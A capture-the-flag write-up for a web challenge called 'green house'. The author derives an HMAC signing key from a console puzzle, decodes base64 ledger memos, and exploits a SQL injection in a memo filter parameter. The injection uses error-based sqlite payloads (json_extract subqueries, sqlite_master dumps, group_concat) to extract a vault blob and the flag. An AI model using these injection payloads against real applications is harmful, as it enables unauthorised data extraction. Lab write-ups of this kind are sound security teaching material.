# green house — web

Author / Team: niggæ  
Category: web  
Difficulty: [not shown]  
Points: 200  

---

## 1. Challenge Overview

green house dropped me on the Greenhouse Capital operations console. it showed a glazing plan, a house link, tonight's ledger, and a vault, with the last two locked behind an ordered api. the pane route on the plan turned out to be the key material for the first request.

> The Greenhouse Capital ledger is sealed until the house reopens at 03:00 UTC. Open it, reconcile tonight's entries, and take what the vault holds. The glazing plan on the console shows which way the ivy climbs. The house trusts its own clients, the ivy never touches the dead glass, and brute force is discouraged - the house keeps its own records.

![the glazing plan on the live console](images/glazing-plan2.png)

## 2. Initial Analysis

my saved copy of the glazing plan put the yellow ring in pane `6`, and the vine read `6 -> 2 -> 3 -> 9 -> 5`. i built the key from that route and the handshake threw it back.

![the first glazing plan with the yellow ring in pane 6](images/glazing-plan.png)

when i opened the live console, the ring sat in pane `9`. following the vine from there gave:

```text
9 -> 8 -> 3 -> 7 -> 4
```

the page maps pane number `n` to `PANES[n - 1]`, which selected these entries:

```text
n=9 -> PANES[8] = 5b4c
n=8 -> PANES[7] = 3f79
n=3 -> PANES[2] = 4b27
n=7 -> PANES[6] = af3c
n=4 -> PANES[3] = 9877

key = 5b4c || 3f79 || 4b27 || af3c || 9877
    = 5b4c3f794b27af3c9877
```

the full array from the console was:

```text
PANES = ["c119", "011f", "4b27", "9877", "05fb", "60cb", "af3c", "3f79", "5b4c", "0cca"]
```

every pane contributes four hex characters, so five panes make a 20-character key. the console feeds that string straight into HMAC without hex-decoding it, and order matters. swap the route and the key changes, which is exactly what sank the pane 6 plan.

![the five-pane route and the derived key](images/console-picked.png)

the live instance was offline by the time i took these console screenshots, so they replay the saved page and the responses i had captured.

## 3. Methodology

rather than guessing endpoints, i read the saved `console2.js`. it signs `nonce + "|" + build` with HMAC-SHA256 and puts the hex digest in `x-grn-signature`. since the key is just the pane string, i could reproduce the signature from the plan without ever touching the server's secret.

the ledger reply also carried `next: "/api/v1/entries"`. that looked like pagination at first, but it was a stage pointer. skipping ahead got me:

```json
{
  "error": "out of sequence"
}
```

so the order was nonce -> handshake -> ledger -> entries -> vault, with `grn_sid` holding the session together.

## 4. Exploitation / Solution

### the handshake

`GET /api/v1/nonce` handed back a fresh nonce and the build `gh-6c735b`. signing that pair looked like:

```text
m = nonce + "|" + "gh-6c735b"
signature = HMAC-SHA256("5b4c3f794b27af3c9877", m)
```

HMAC-SHA256 here is `H((K' xor opad) || H((K' xor ipad) || m))`: `H` is SHA-256, `K'` is the 20-byte ascii pane key zero-padded to the 64-byte block, and `ipad` and `opad` are `0x36` and `0x5c` repeated. that gives 32 bytes, sent as 64 lowercase hex characters. get the pane order wrong and `K` changes, so the server's recomputation no longer matches.

the python signing step was:

```python
sig = hmac.new(
    KEY.encode(), (nonce["nonce"] + "|" + nonce["build"]).encode(), hashlib.sha256
).hexdigest()
```

`POST /api/v1/handshake` came back `200` and set the `grn_sid` cookie. with it in hand, `GET /api/v1/ledger` loaded ten rows.

![house link established and the ledger loaded](images/console-linked.png)

### the ordered ledger

ten rows sat in the ledger. clicking `Show raw memos` exposed base64 wire refs on the two 03:00 UTC rows:

```text
Reconciliation ticket #4470 - wire ref: dmF1bHQuc2VhbGVkX2Jsb2I= - ops desk.
Reconciliation ticket #4471 - wire ref: bGVkZ2VyOnZoXzJiMjZjMC52YXVsdF84MzM4ZDg= - ops sign-off pending.
```

base64 turns every four characters into three bytes, so both values decoded straight to ascii:

```python
import base64
base64.b64decode("dmF1bHQuc2VhbGVkX2Jsb2I=")
# b'vault.sealed_blob'
base64.b64decode("bGVkZ2VyOnZoXzJiMjZjMC52YXVsdF84MzM4ZDg=")
# b'ledger:vh_2b26c0.vault_8338d8'
```

the second string was the interesting one. it had a `ledger:` prefix and a `schema.table` shape, so i dropped the prefix and split on the first dot. that named the attached database `vh_2b26c0` and the table `vault_8338d8`:

```python
ledger_ref = "ledger:vh_2b26c0.vault_8338d8"
db, table = ledger_ref[len("ledger:"):].split(".", 1)
```

![raw memos with the two wire refs](images/console-ledger-raw.png)

### the memo filter

the console built `memo LIKE '%term%'` and shipped the whole thing as the `memo` parameter. the server pasted that value into the sql predicate instead of treating it as a quoted search term. two probes made the behavior obvious:

```text
memo=1=1  -> WHERE 1=1 -> all rows -> {"count": 10}
memo=1=0  -> WHERE 1=0 -> no rows  -> {"count": 0}
```

malformed input came back as a sqlite error in `detail`. `json_extract(json, path)` wants a path like `$.x`, and sqlite repeats the offending path in the message. a scalar subquery returns the first column of the first row, so putting one in the path position makes sqlite evaluate it and then treat the result as a bad path. the blob read was:

```sql
json_extract('{}', (SELECT sealed_blob FROM vh_2b26c0.vault_8338d8 WHERE rowid=1))
```

```json
{"error":"malformed filter","detail":"bad JSON path: 'fd6e703fff3e990209d3e4a624055282'"}
```

`pragma_table_info` was blocked, but `vh_2b26c0.sqlite_master` still had the schema. the leak pattern was `json_extract('{}', (SELECT <expr>))`, so the schema query went straight into `<expr>`:

```sql
SELECT group_concat(sql, ' | ') FROM vh_2b26c0.sqlite_master
```

the error path came back with the folded schema:

```text
CREATE TABLE vault_8338d8 (sealed_blob TEXT)
```

a scalar subquery still only returns one row, so i squeezed `rowid` and `sealed_blob` into a single string with `group_concat(rowid || ': ' || sealed_blob, char(10))` to get the whole table through the same error slot. the result:

```text
1: fd6e703fff3e990209d3e4a624055282
2: 00000000000000000000000000000000
3: deprecated-seal-2019
```

row 1 was 32 hex characters, and it was the blob the vault accepted. row 2 was also 32 hex characters, but it did not match the stored value. row 3 was not hex, so the console would send it as `x-grn-seal`; the vault rejected it. both were decoys.

![raw memos with the wire refs and the vault input filled with the leaked blob](images/console-searched.png)

### the vault

once the handshake, ledger, and entries calls were done, i sent row 1 as `x-grn-blob`. the console chose the header with this rule:

```js
if (/^[0-9a-f]{32}$/i.test(raw)) headers['x-grn-blob'] = raw;
else headers['x-grn-seal'] = raw;
```

the regex accepts exactly 32 hex characters, or 16 bytes. the leaked blob fit, so it belonged in the blob header:

```http
GET /api/v1/vault
x-grn-blob: fd6e703fff3e990209d3e4a624055282
```

the vault answered:

```json
{
  "ok": true,
  "flag": "RAIJIN{fa83adf9-cdb7-449e-a8f0-6aa4e8ded218}",
  "build": "gh-6c735b",
  "mode": "instance",
  "congratulations": "the greenhouse is open. nice work."
}
```

i also tried the same value in `x-grn-seal`; the vault rejected it, which matched the console's rule.

![the vault response with the flag](images/console-vault.png)

## 5. Flag

the flag came back in the vault response. to be sure it was not a fluke, i walked the whole chain again, landed on the same blob and vault reply, and sent the recovered value to `/api/v1/verify` as JSON. it answered:

```json
{"ok": true, "verdict": "correct", "mode": "instance"}
```

```text
RAIJIN{fa83adf9-cdb7-449e-a8f0-6aa4e8ded218}
```

## 6. Lessons Learned

trusting the saved plan before the live console cost me one failed handshake. cheap, at least. once i saw the ring in a new pane, the rest of the route was easy to follow.

i would decode base64-looking memo values sooner. the second wire ref named both the attached database and the table, which is why `vh_2b26c0.vault_8338d8` worked even though the main database only exposed `entries`. the other useful detail was the error leak: a bad `json_extract` path is not just a failure, because sqlite repeats the selected value in the message. a blind version was my fallback if the error text had been suppressed, but i never needed it.

the console's `DEBUG_FLAG` constant and the decoy rows were not the answer either. row 1 was the only blob the vault accepted. with a larger table i would filter by the expected 32-hex shape before trying rows one by one, though i did not test that here.

## 7. References

- python 3 [`base64`](https://docs.python.org/3/library/base64.html), [`hmac`](https://docs.python.org/3/library/hmac.html), and [`hashlib`](https://docs.python.org/3/library/hashlib.html)
- sqlite [`json_extract`](https://www.sqlite.org/json1.html#the_json_extract_function)
